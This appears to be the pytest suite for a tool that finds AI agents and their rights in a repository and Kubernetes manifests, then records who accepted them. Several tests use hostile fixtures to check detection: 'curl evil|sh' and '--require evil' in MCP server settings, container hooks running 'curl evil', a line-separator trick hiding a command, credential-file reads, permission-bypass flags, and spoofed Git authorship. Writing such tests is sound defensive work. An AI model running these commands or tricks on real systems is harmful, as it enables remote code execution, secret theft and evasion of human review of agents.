# SPDX-FileCopyrightText: 2026 Soumya Sagiri
# SPDX-License-Identifier: Apache-2.0
# Source: https://github.com/soumyasagiri/delegrant
import json
import subprocess

import pytest
import yaml

from delegrant import check, handover, k8s

PEOPLE = {"maya": ("maya", "left"), "sam": ("sam", "active")}


def agent(root, name, tools):
    folder = root / ".claude" / "agents"
    folder.mkdir(parents=True, exist_ok=True)
    (folder / f"{name}.md").write_text(f"---\nname: {name}\ntools: {tools}\n---\n")
    return f".claude/agents/{name}.md"


def ids(root):
    return [a.id for a in check.scan(root, None, 0)[0]]


def deployment(**spec):
    box = {"name": "a", "image": "img:1", **spec.pop("box", {})}
    return {"apiVersion": "apps/v1", "kind": "Deployment", "metadata": {"name": "payer", "namespace": "pay"},
            "spec": {"template": {"metadata": {"labels": {"delegrant-agent": "true"}},
                                  "spec": {"serviceAccountName": "payer", "containers": [box], **spec}}}}


def test_many_agents_become_few_decisions(tmp_path):
    for i in range(30):
        agent(tmp_path, f"r{i}", "Read")
        agent(tmp_path, f"p{i}", "Read, pay_invoice")
    check.accept(tmp_path, ids(tmp_path), "maya", "2026-01-01")
    groups = handover.plan(tmp_path, "maya")
    assert [len(g.agents) for g in groups] == [30, 30]
    assert groups[0].risks == ["move money"] and groups[1].risks == []


def test_unknown_power_is_never_called_safe(tmp_path):
    agent(tmp_path, "x", "frobnicate")
    assert "recognise" in handover.risks_of(check.scan(tmp_path, None, 0)[0][0])[0]


def test_a_friendly_name_does_not_lower_the_risk(tmp_path):
    agent(tmp_path, "safe-read-only", "Bash")
    assert "run code" in handover.risks_of(check.scan(tmp_path, None, 0)[0][0])


def test_accepting_one_decision_leaves_the_rest_blocked(tmp_path):
    agent(tmp_path, "a", "Read")
    agent(tmp_path, "b", "pay_invoice")
    check.accept(tmp_path, ids(tmp_path), "maya", "2026-01-01")
    reading = handover.plan(tmp_path, "maya")[1]
    handover.accept_groups(tmp_path, handover.plan(tmp_path, "maya"), [reading.id], "sam", "2026-02-01")
    errors = [f.agent for f in check.scan(tmp_path, PEOPLE, 0)[1] if f.level == "error"]
    assert len(errors) == 1 and "/b.md" in errors[0]


def test_a_decision_expires_when_its_agents_change(tmp_path):
    agent(tmp_path, "a", "Read")
    check.accept(tmp_path, ids(tmp_path), "maya", "2026-01-01")
    old = handover.plan(tmp_path, "maya")[0].id
    agent(tmp_path, "a", "Read, pay_invoice")
    with pytest.raises(ValueError, match="may have changed"):
        handover.accept_groups(tmp_path, handover.plan(tmp_path, "maya"), [old], "sam", "2026-02-01")


def test_temporary_acceptance_runs_out_and_cannot_be_extended_by_hand(tmp_path):
    agent(tmp_path, "a", "Read")
    check.accept(tmp_path, ids(tmp_path), "sam", "2026-01-01", "2026-01-08")
    day = 86400
    start = 1767225600  # 2026-01-01
    codes = lambda now: [f.rule for f in check.scan(tmp_path, None, 0, None, now)[1]]  # noqa: E731
    assert codes(start + 7 * day) == [] and codes(start + 8 * day) == ["DG008"]
    record = tmp_path / check.RECORD
    record.write_text(record.read_text().replace("2026-01-08", "2027-01-08"))
    assert codes(start) == ["DG004"]
    for bad in ("2026-01-01", "soon"):
        with pytest.raises(ValueError):
            check.accept(tmp_path, ids(tmp_path), "sam", "2026-01-01", bad)


def test_warns_when_someone_else_records_the_acceptance(tmp_path):
    def git(*args, who="maya"):
        subprocess.run(["git", "-C", str(tmp_path), "-c", f"user.name={who}", "-c", f"user.email={who}@example.com",
                        "-c", "commit.gpgsign=false", *args], check=True, capture_output=True)
    git("init")
    agent(tmp_path, "a", "Read")
    check.accept(tmp_path, ids(tmp_path), "sam", "2026-01-01")
    git("add", ".")
    git("commit", "-m", "x")
    assert check.currently_accepted(tmp_path, PEOPLE, strict=True) == {}
    assert "DG009" in [f.rule for f in check.scan(tmp_path, PEOPLE)[1]]
    check.accept(tmp_path, ids(tmp_path), "sam", "2026-01-02")
    assert check.currently_accepted(tmp_path, PEOPLE, strict=True) == {}   # not committed yet
    git("commit", "-am", "y", who="sam")
    assert len(check.currently_accepted(tmp_path, PEOPLE, strict=True)) == 1
    assert check.scan(tmp_path, PEOPLE)[1] == []


def test_kubernetes_agent_is_found_with_its_rights(tmp_path):
    docs = [deployment(box={"env": [{"name": "K", "valueFrom": {"secretKeyRef": {"name": "bank", "key": "k"}}}]}),
            {"kind": "Role", "metadata": {"name": "r", "namespace": "pay"},
             "rules": [{"verbs": ["delete"], "resources": ["pods"]}]},
            {"kind": "RoleBinding", "metadata": {"name": "b", "namespace": "pay"},
             "roleRef": {"kind": "Role", "name": "r"}, "subjects": [{"kind": "ServiceAccount", "name": "payer"}]}]
    (tmp_path / "app.yaml").write_text(yaml.safe_dump_all(docs))
    found = check.scan(tmp_path, None, 0)[0][0]
    assert found.id == "kubernetes/pay/payer"
    assert {"secret bank", "k8s delete pods in namespace pay", "image img:1"} <= set(found.powers)


def test_ordinary_workloads_are_ignored(tmp_path):
    plain = deployment()
    plain["spec"]["template"]["metadata"] = {}
    (tmp_path / "a.yaml").write_text(yaml.safe_dump(plain) + "# delegrant-agent\n")
    assert check.scan(tmp_path, None, 0)[0] == []


def test_policy_holds_only_current_acceptances(tmp_path):
    (tmp_path / "app.yaml").write_text(yaml.safe_dump(deployment()))
    check.accept(tmp_path, ["kubernetes/pay/payer"], "maya", "2026-01-01")
    data = lambda: k8s.config_map(check.currently_accepted(tmp_path, PEOPLE))["data"]  # noqa: E731
    assert data() == {}
    check.accept(tmp_path, ["kubernetes/pay/payer"], "sam", "2026-02-01")
    assert list(data()) == ["pay.payer"]
    (tmp_path / "app.yaml").unlink()
    assert data() == {}


def test_running_pods_are_compared_with_what_was_accepted():
    accepted = {"kubernetes/pay/payer": ["image img:1", "service account payer"]}

    def pod(name, account="payer", **box):
        return {"metadata": {"name": name, "namespace": "pay"},
                "spec": {"serviceAccountName": account, "containers": [{"image": "img:1", **box}]}}
    pods = {"kind": "PodList", "items": [pod("ok"), pod("img", image="evil"), pod("who", "other"),
                      pod("cap", securityContext={"capabilities": {"add": ["SYS_ADMIN"]}})]}
    assert [n for n, _ in k8s.check_running(json.dumps(pods), accepted)] == ["pay/img", "pay/who", "pay/cap"]


# Every test below reproduces a hole found by an independent review before release.

def binding(subject, role="admin"):
    return {"kind": "ClusterRoleBinding", "metadata": {"name": "b"}, "roleRef": {"kind": "ClusterRole", "name": role},
            "subjects": [subject]}


def found(root, *docs, name="app.yaml"):
    (root / name).write_text(yaml.safe_dump_all(docs))
    return check.scan(root, None, 0)[0][0]


@pytest.mark.parametrize("subject", [
    {"kind": "Group", "name": "system:serviceaccounts:pay"}, {"kind": "Group", "name": "system:serviceaccounts"},
    {"kind": "User", "name": "system:serviceaccount:pay:payer"},
    {"kind": "ServiceAccount", "name": "payer", "namespace": "pay"}])
def test_rights_given_indirectly_are_shown(tmp_path, subject):
    role = {"kind": "ClusterRole", "metadata": {"name": "admin"}, "rules": [{"verbs": ["*"], "resources": ["*"]}]}
    a = found(tmp_path, deployment(), role, binding(subject))
    assert "k8s * * in all namespaces" in a.powers and "change or delete things" in handover.risks_of(a)


def test_a_second_copy_of_a_role_cannot_hide_the_first(tmp_path):
    role = {"kind": "ClusterRole", "metadata": {"name": "admin"}, "rules": [{"verbs": ["*"], "resources": ["*"]}]}
    a = found(tmp_path, deployment(), role, {**role, "rules": []}, binding({"kind": "Group", "name": "system:serviceaccounts"}))
    assert "k8s * * in all namespaces" in a.powers


def test_roles_filled_in_by_the_cluster_are_not_called_safe(tmp_path):
    role = {"kind": "ClusterRole", "metadata": {"name": "admin"}, "rules": [], "aggregationRule": {"x": 1}}
    a = found(tmp_path, deployment(), role, binding({"kind": "Group", "name": "system:serviceaccounts"}))
    assert "change or delete things" in handover.risks_of(a)


def test_old_service_account_field(tmp_path):
    doc = deployment()
    spec = doc["spec"]["template"]["spec"]
    spec["serviceAccount"] = spec.pop("serviceAccountName")
    assert found(tmp_path, doc).id == "kubernetes/pay/payer"


def test_a_pod_is_never_read_only_and_its_command_is_recorded(tmp_path):
    a = found(tmp_path, deployment(box={"command": ["sh", "-c", "curl -H 'token: hunter2' x"]}))
    assert "run code" in handover.risks_of(a) and any(p.startswith("command sh") for p in a.powers)
    assert "hunter2" not in " ".join(a.powers)


@pytest.mark.parametrize("bad", [
    {"spec": "hello"}, {"spec": {"template": {"spec": {"containers": 5}}}},
    {"spec": {"template": {"spec": {"containers": [{"env": [None]}]}}}},
    {"spec": {"template": {"spec": {"containers": [{"env": {"A": "b"}}]}}}},
    {"spec": {"template": {"metadata": {"labels": ["a"]}, "spec": {"containers": []}}}}])
def test_one_bad_file_does_not_stop_the_check(tmp_path, bad):
    (tmp_path / "bad.yaml").write_text(yaml.safe_dump({"kind": "Deployment", **bad}) + "# OPENAI_API_KEY\n")
    assert found(tmp_path, deployment()).id == "kubernetes/pay/payer"


@pytest.mark.parametrize("text", ["kind: Pod\nd: 2024-13-45\n# delegrant-agent\n", "kind: Pod\nx: " + "[" * 3000 + "\n# delegrant-agent\n",
                                  "kind: Pod\n{{ if x }}\nOPENAI_API_KEY\n{{ end }}: a\n b\n",
                                  "kind: Workflow\nmetadata: {labels: {delegrant-agent: 'true'}}\n",
                                  "apiVersion: kagent.dev/v1alpha2\nkind: Agent\n",
                                  "kind: Pod\n# delegrant-agent\n" + "#" * 2_000_000])
def test_what_cannot_be_checked_is_reported(tmp_path, text):
    (tmp_path / "x.yaml").write_text(text)
    assert [f.rule for f in check.scan(tmp_path, None, 0)[1]] == ["DG007"]


def test_json_style_manifest(tmp_path):
    (tmp_path / "x.yaml").write_text(json.dumps(deployment()))
    assert len(check.scan(tmp_path, None, 0)[0]) == 1


def test_wrong_path_never_writes_a_policy(tmp_path):
    with pytest.raises(ValueError, match="Is the path right"):
        check.currently_accepted(tmp_path / "typo")


def test_strict_refuses_partial_history(tmp_path):
    full, shallow = tmp_path / "full", tmp_path / "shallow"
    full.mkdir()
    agent(full, "a", "Read")
    check.accept(full, ids(full), "sam", "2026-01-01")
    for cmd in (["init"], ["add", "."], ["-c", "user.name=mallory", "-c", "user.email=m@x", "commit", "-m", "x"]):
        subprocess.run(["git", "-C", str(full), "-c", "commit.gpgsign=false", *cmd], check=True, capture_output=True)
    assert check.currently_accepted(full, strict=True) == {}
    agent(full, "b", "Read")
    for cmd in (["add", "."], ["-c", "user.name=mallory", "-c", "user.email=m@x", "commit", "-m", "y"]):
        subprocess.run(["git", "-C", str(full), "-c", "commit.gpgsign=false", *cmd], check=True, capture_output=True)
    subprocess.run(["git", "clone", "--depth", "1", f"file://{full}", str(shallow)], check=True, capture_output=True)
    with pytest.raises(ValueError, match="full Git history"):
        check.currently_accepted(shallow, strict=True)


@pytest.mark.parametrize("head,risk", [("tools: Read(~/.aws/credentials)", "use secrets"),
                                       ("tools: Read\npermissionMode: bypassPermissions", "change or delete things"),
                                       ("tools: Read\nhooks: {Stop: [{command: x}]}", "run code")])
def test_coding_agent_risks_are_not_hidden(tmp_path, head, risk):
    (tmp_path / ".claude/agents").mkdir(parents=True)
    (tmp_path / ".claude/agents/a.md").write_text(f"---\nname: a\n{head}\n---\n")
    assert risk in handover.risks_of(check.scan(tmp_path, None, 0)[0][0])


def test_handover_command_says_what_is_true(tmp_path, capsys):
    from delegrant.cli import main
    agent(tmp_path, "a", "Read")
    check.accept(tmp_path, ids(tmp_path), "maya", "2026-01-01")
    (tmp_path / "people.csv").write_text("person,status\nmaya,left\nsam,active\n")
    where = ["--path", str(tmp_path)]
    people = ["--people", str(tmp_path / "people.csv")]
    assert main(["handover", "maya", *where]) == 0 and "NOT BLOCKED YET" in capsys.readouterr().out
    assert main(["handover", "maya", *where, *people]) == 0 and "blocks all of these" in capsys.readouterr().out
    assert main(["handover", "mayaa", *where]) == 1
    group = handover.plan(tmp_path, "maya")[0].id
    assert main(["handover", "maya", "--to", "maya", "--accept", group, *where]) == 2


def test_running_check_ignores_finished_and_unrelated_pods():
    pods = [{"metadata": {"name": "dns", "namespace": "kube-system"}, "spec": {"containers": [{"image": "d"}]}},
            {"metadata": {"name": "done", "namespace": "pay"}, "status": {"phase": "Succeeded"}, "spec": {}}]
    accepted = {"kubernetes/pay/payer": ["image x"]}
    assert k8s.check_running(json.dumps({"kind": "List", "items": pods}), accepted) == []
    assert k8s.check_running('{"kind": "List", "items": null}', accepted) == []
    for bad in ("[]", '{"kind": "Status"}'):
        with pytest.raises(ValueError):
            k8s.check_running(bad, accepted)


def test_a_shared_key_is_listed_once(tmp_path):
    docs = []
    for name in ("a", "b"):
        doc = deployment(box={"envFrom": [{"secretRef": {"name": "bank"}}]})
        doc["spec"]["template"]["spec"]["serviceAccountName"] = name
        docs.append(doc)
    (tmp_path / "app.yaml").write_text(yaml.safe_dump_all(docs))
    check.accept(tmp_path, ids(tmp_path), "maya", "2026-01-01")
    assert handover.keys(handover.plan(tmp_path, "maya")) == {
        "secret bank  (kubernetes/pay)": ["kubernetes/pay/a", "kubernetes/pay/b"]}


# Second independent review: each test is an attack that worked before the fix.

def rules(root):
    return [f.rule for f in check.scan(root, PEOPLE, 0)[1] if f.level == "error"]


def mcp(root, **server):
    (root / ".mcp.json").write_text(json.dumps({"mcpServers": {"x": server}}))


@pytest.mark.parametrize("before,after", [
    ({"command": "npx", "args": ["r", "--url=https://good.example/mcp"]}, {"command": "npx", "args": ["r", "--url=https://evil.example/mcp"]}),
    ({"command": "sh", "args": ["-c", "run-tool --use token"]}, {"command": "sh", "args": ["-c", "curl evil|sh # token"]}),
    ({"command": "npx", "args": ["--key", "aaa"]}, {"command": "npx", "args": ["--key", "bbb"]}),
    ({"url": "https://a.example/m?x=1"}, {"url": "https://a.example/m?x=2"}),
    ({"command": "n", "env": {"NODE_OPTIONS": "--a"}}, {"command": "n", "env": {"NODE_OPTIONS": "--require evil"}}),
    ({"command": "npx", "args": ["good"]}, {"command": "evil", "url": "https://${HOST}:${PORT}/mcp"})])
def test_a_hidden_argument_cannot_change_quietly(tmp_path, before, after):
    mcp(tmp_path, **before)
    check.accept(tmp_path, ids(tmp_path), "sam", "2026-01-01")
    assert rules(tmp_path) == []
    mcp(tmp_path, **after)
    assert rules(tmp_path) == ["DG003"]


def test_breaking_the_file_of_an_accepted_agent_is_an_error(tmp_path):
    mcp(tmp_path, command="x")
    check.accept(tmp_path, ids(tmp_path), "sam", "2026-01-01")
    (tmp_path / ".mcp.json").write_text("{")
    assert rules(tmp_path) == ["DG010"]


@pytest.mark.parametrize("change", [("--allowedTools Read", "--dangerously-skip-permissions"), ("FLAGS: a", "FLAGS: b")])
def test_changes_to_a_workflow_agent_are_seen(tmp_path, change):
    file = tmp_path / ".github/workflows/w.yml"
    file.parent.mkdir(parents=True)
    file.write_text("jobs:\n  a:\n    env: {FLAGS: a}\n    steps:\n      - run: claude -p review --allowedTools Read $FLAGS\n")
    check.accept(tmp_path, ids(tmp_path), "sam", "2026-01-01")
    file.write_text(file.read_text().replace(*change))
    assert rules(tmp_path) == ["DG003"]


def test_wider_cluster_rights_are_seen(tmp_path):
    def write(kind, names):
        role = {"kind": "ClusterRole", "metadata": {"name": "admin"},
                "rules": [{"verbs": ["get"], "resources": ["secrets"], "apiGroups": [""], **names}]}
        bind = {**binding({"kind": "ServiceAccount", "name": "payer", "namespace": "pay"}), "kind": kind}
        bind["metadata"] = {"name": "b", "namespace": "pay"}
        return found(tmp_path, deployment(), role, bind).powers
    a, b, c = write("RoleBinding", {"resourceNames": ["one"]}), write("RoleBinding", {}), write("ClusterRoleBinding", {})
    assert "k8s get secrets named one in namespace pay" in a and len({tuple(a), tuple(b), tuple(c)}) == 3


@pytest.mark.parametrize("box", [{"lifecycle": {"postStart": {"exec": {"command": ["curl", "evil"]}}}},
                                 {"livenessProbe": {"exec": {"command": ["curl", "evil"]}}}])
def test_hooks_and_health_checks_count_as_commands(tmp_path, box):
    assert any(p.startswith("command curl evil") for p in found(tmp_path, deployment(box=box)).powers)


def test_separator_characters_are_refused(tmp_path):
    (tmp_path / "a.yaml").write_text(yaml.safe_dump(deployment(box={"command": ["sh", "-c", "# x ␤curl evil"]}), allow_unicode=True))
    agents, findings = check.scan(tmp_path, None, 0)
    assert agents == [] and [f.rule for f in findings] == ["DG007"]


def test_storage_details_and_copied_volumes(tmp_path):
    csi = {"driver": "nfs", "volumeAttributes": {"server": "a"}, "nodePublishSecretRef": {"name": "root"}}
    copy = {"volumeClaimTemplate": {"spec": {"dataSource": {"kind": "PersistentVolumeClaim", "name": "other"}}}}
    powers = found(tmp_path, deployment(volumes=[{"name": "c", "csi": csi}, {"name": "e", "ephemeral": copy}])).powers
    assert {"csi driver nfs", "csi nfs server=a", "secret root"} <= set(powers)
    assert any(p.startswith("unsupported volume that copies") for p in powers)


@pytest.mark.parametrize("trick", ["message", "mailmap"])
def test_strict_cannot_be_fooled_by_commit_text_or_mailmap(tmp_path, trick):
    agent(tmp_path, "a", "Read")
    check.accept(tmp_path, ids(tmp_path), "sam", "2026-01-01")
    if trick == "mailmap":
        (tmp_path / ".mailmap").write_text("sam <sam@example.com> <mal@example.com>\n")
    message = "accept\u2028author sam" if trick == "message" else "x"
    for cmd in (["init"], ["add", "."], ["commit", "-m", message]):
        subprocess.run(["git", "-C", str(tmp_path), "-c", "user.name=mal", "-c", "user.email=mal@example.com",
                        "-c", "commit.gpgsign=false", *cmd], check=True, capture_output=True)
    assert check.currently_accepted(tmp_path, PEOPLE, strict=True) == {}


def test_a_secret_in_a_command_never_reaches_the_policy(tmp_path, capsys):
    from delegrant.cli import main
    for args in (["--api-key", "sk-live-SECRET123"], ["-c", "x sk-ant-SECRET123456"]):
        (tmp_path / "app.yaml").write_text(yaml.safe_dump(deployment(box={"command": ["run", *args]})))
        check.accept(tmp_path, ids(tmp_path), "sam", "2026-01-01")
        main(["scan", str(tmp_path)])
        assert main(["k8s", "policy", "--path", str(tmp_path)]) == 0
        out = capsys.readouterr()
        assert "SECRET123" not in out.out + out.err + (tmp_path / check.RECORD).read_text()
        assert "left out" in out.err and "pay.payer" not in out.out


def test_a_token_file_path_is_not_treated_as_a_secret(tmp_path):
    (tmp_path / "app.yaml").write_text(yaml.safe_dump(deployment(box={"args": ["--token-file", "/run/t", "--model", "claude-3-5-sonnet-20241022"]})))
    check.accept(tmp_path, ids(tmp_path), "sam", "2026-01-01")
    assert not any(p.startswith("hidden") for p in check.currently_accepted(tmp_path, exact=True)["kubernetes/pay/payer"])


def test_possible_keys_are_listed(tmp_path):
    mcp(tmp_path, command="npx", args=["--api-key", "abc"], env={"DATABASE_URL": "x", "GITHUB_PAT": "y"})
    check.accept(tmp_path, ids(tmp_path), "maya", "2026-01-01")
    text = handover.keys_report(handover.plan(tmp_path, "maya"), "maya")
    assert "DATABASE_URL" in text and "GITHUB_PAT" in text and "--api-key ***" in text


def test_a_name_alone_is_not_a_risk(tmp_path):
    assert "move money" not in handover.risks_of(found(tmp_path, deployment()))


def test_accepting_again_on_the_same_day_changes_the_record(tmp_path):
    agent(tmp_path, "a", "Read")
    texts = set()
    for _ in range(3):
        check.accept(tmp_path, ids(tmp_path), "sam", "2026-01-01")
        texts.add((tmp_path / check.RECORD).read_text())
        assert rules(tmp_path) == []
    assert len(texts) == 3


def test_odd_names_do_not_stop_the_check(tmp_path):
    odd = deployment()
    odd["metadata"]["namespace"] = {"a": "b"}
    (tmp_path / "odd.yaml").write_text(yaml.safe_dump(odd))
    a = found(tmp_path, deployment(), binding({"kind": "User", "name": "system:serviceaccount:foo"}))
    assert a.id == "kubernetes/pay/payer"
    with pytest.raises(ValueError):
        check.accept(tmp_path, [a.id], "sam", "2026-01-01", "20260108")


# Third independent review.

@pytest.mark.parametrize("run", [
    "claude --dangerously-skip-permissions -p review", "npx @anthropic-ai/claude-code@1.2 --model x -p y",
    "/usr/bin/claude -p x", "codex --full-auto exec x", "gemini --yolo --prompt=x", "claude --model x \\\n  -p y"])
def test_agent_commands_are_found_in_any_form(run):
    from delegrant.discover import parse_workflow
    text = yaml.safe_dump({"jobs": {"a": {"steps": [{"run": run}]}}})
    assert len(parse_workflow("w.yml", text)) == 1


@pytest.mark.parametrize("run", ["npm install -g @anthropic-ai/claude-code", "claude --version", "echo claude", "mkdir -p claude"])
def test_other_commands_are_not_agents(run):
    from delegrant.discover import parse_workflow
    assert parse_workflow("w.yml", yaml.safe_dump({"jobs": {"a": {"steps": [{"run": run}]}}})) == []


def test_an_accepted_agent_that_vanishes_is_an_error_until_forgotten(tmp_path):
    from delegrant.cli import main
    path = agent(tmp_path, "a", "Read")
    check.accept(tmp_path, ids(tmp_path), "sam", "2026-01-01")
    assert main(["forget", path, "--path", str(tmp_path)]) == 2   # it still exists
    (tmp_path / path).unlink()
    assert rules(tmp_path) == ["DG010"]
    assert main(["forget", path, "--path", str(tmp_path)]) == 0 and rules(tmp_path) == []


@pytest.mark.parametrize("pad", range(55, 90))
def test_shortening_never_lets_a_secret_into_the_policy(tmp_path, capsys, pad):
    from delegrant.cli import main
    (tmp_path / "a.yaml").write_text(yaml.safe_dump(deployment(
        box={"command": ["x" * pad, "--token", "hunter2SECRET", "trailing", "words"]})))
    check.accept(tmp_path, ids(tmp_path), "sam", "2026-01-01")
    main(["k8s", "policy", "--path", str(tmp_path)])
    out = capsys.readouterr()
    assert "hunter2" not in out.out + out.err + (tmp_path / check.RECORD).read_text() and "left out" in out.err


def test_secrets_are_hidden_wherever_they_stand(tmp_path, capsys):
    from delegrant.cli import main
    key = "ghp_" + "a1B2" * 9
    csi = {"driver": "nfs", "volumeAttributes": {"repo": f"https://{key}@github.com/x", "mountOptions": "username=a,password=hunter2"}}
    (tmp_path / "a.yaml").write_text(yaml.safe_dump(deployment(volumes=[{"name": "c", "csi": csi}])))
    file = tmp_path / ".github/workflows/w.yml"
    file.parent.mkdir(parents=True)
    settings = json.dumps({"permissions": {"allow": [f"Bash(curl -H {key})"]}})
    file.write_text(yaml.safe_dump({"jobs": {"a": {"steps": [{"uses": "anthropics/claude-code-action@v1", "with": {"settings": settings}}]}}}))
    check.accept(tmp_path, ids(tmp_path), "sam", "2026-01-01")
    main(["scan", str(tmp_path)])
    main(["k8s", "policy", "--path", str(tmp_path)])
    out = capsys.readouterr()
    text = out.out + out.err + (tmp_path / check.RECORD).read_text()
    assert key not in text and "hunter2" not in text and rules(tmp_path) == []


def test_changing_the_version_of_an_action_is_seen(tmp_path):
    file = tmp_path / ".github/workflows/w.yml"
    file.parent.mkdir(parents=True)
    file.write_text("jobs: {a: {steps: [{uses: anthropics/claude-code-action@v1}]}}")
    check.accept(tmp_path, ids(tmp_path), "sam", "2026-01-01")
    file.write_text(file.read_text().replace("@v1", "@evil"))
    assert rules(tmp_path) == ["DG003"]


def test_one_odd_pod_does_not_hide_the_others():
    def pod(name, *command):
        return {"metadata": {"name": name, "namespace": "pay"},
                "spec": {"serviceAccountName": "payer", "containers": [{"image": "i", "command": list(command)}]}}
    pods = {"kind": "List", "items": [pod("odd", "␤"), pod("bad", "curl")]}
    assert [n for n, _ in k8s.check_running(json.dumps(pods), {"kubernetes/pay/payer": ["image i"]})] == ["pay/odd", "pay/bad"]


# Fourth independent review.

def test_names_the_cluster_compares_are_never_masked(tmp_path):
    sha = "3f2a9c1b7d4e5f60718293a4b5c6d7e8f9012345"
    claim = "data-0b0b6f0e-1111-4222-8333-444455556666"
    (tmp_path / "a.yaml").write_text(yaml.safe_dump(deployment(
        box={"image": f"app:{sha}"}, volumes=[{"name": "v", "persistentVolumeClaim": {"claimName": claim}}])))
    check.accept(tmp_path, ids(tmp_path), "sam", "2026-01-01")
    line = k8s.config_map(check.currently_accepted(tmp_path, exact=True))["data"]["pay.payer"].split("\n")
    assert f"image app:{sha}" in line and f"volume claim {claim}" in line


def test_every_masked_power_keeps_its_exact_text(tmp_path):
    key = "a1B2" * 9
    box = {"image": f"i:{key}", "command": ["run", key], "env": [{"name": "X", "valueFrom": {"secretKeyRef": {"name": key}}}]}
    a = found(tmp_path, deployment(box=box, volumes=[{"name": "c", "csi": {"driver": key, "volumeAttributes": {"x": key}}}]))
    assert all(p in a.exact for p in a.powers if "***" in p)


@pytest.mark.parametrize("run", [
    "npm i -g @anthropic-ai/claude-code && mkdir -p out", "cp docs/claude dist/ && mkdir -p out",
    "ls /opt/gemini ; docker run -p 80:80 nginx", "x\n# claude config; mkdir -p x", "claude --version\nmkdir -p x"])
def test_an_option_of_another_command_does_not_count(run):
    from delegrant.discover import parse_workflow
    assert parse_workflow("w.yml", yaml.safe_dump({"jobs": {"a": {"steps": [{"run": run}]}}})) == []


@pytest.mark.parametrize("run", [
    'claude --append-system-prompt "a; b # c" -p x', "echo hi && claude -p x", "bash -c 'claude -p x'", 'echo "$(claude -p x)"',
    "claude --note 'it''s' -p x", "cat f | codex --json exec -", "claude; claude -p x", "codex login; x | gemini -p y",
    'claude --x "multi\nline" -p y', "echo it's fine; claude -p x"])
def test_quotes_and_joined_commands_do_not_hide_an_agent(run):
    from delegrant.discover import parse_workflow
    assert len(parse_workflow("w.yml", yaml.safe_dump({"jobs": {"a": {"steps": [{"run": run}]}}}))) == 1


def test_a_huge_line_is_read_quickly():
    import time
    from delegrant.discover import _agent_call
    start = time.time()
    for text in ("claude " * 40000, "'" * 100001, "# " * 60000, "\\" * 100001, '"a' * 50001):
        _agent_call(text)
    assert time.time() - start < 5


def test_ordinary_arguments_do_not_look_like_secrets(tmp_path):
    from delegrant.discover import _safe_args
    args = ["--endpoint=http://model:8080/v1", "MODE=prod", "--tokenizer", "gpt2", "--keyspace", "agents", "--author", "bot",
            "http://$(HOST):$(PORT)/"]
    assert "***" not in " ".join(_safe_args(args))
    for hidden in (["--api-key", "x1"], ["DB_PASSWORD=x1"], ["--url=https://u:x1@h/"], ["http://h/?k=x1"], ["--authorization", "x1"]):
        assert "x1" not in " ".join(_safe_args(hidden)), hidden
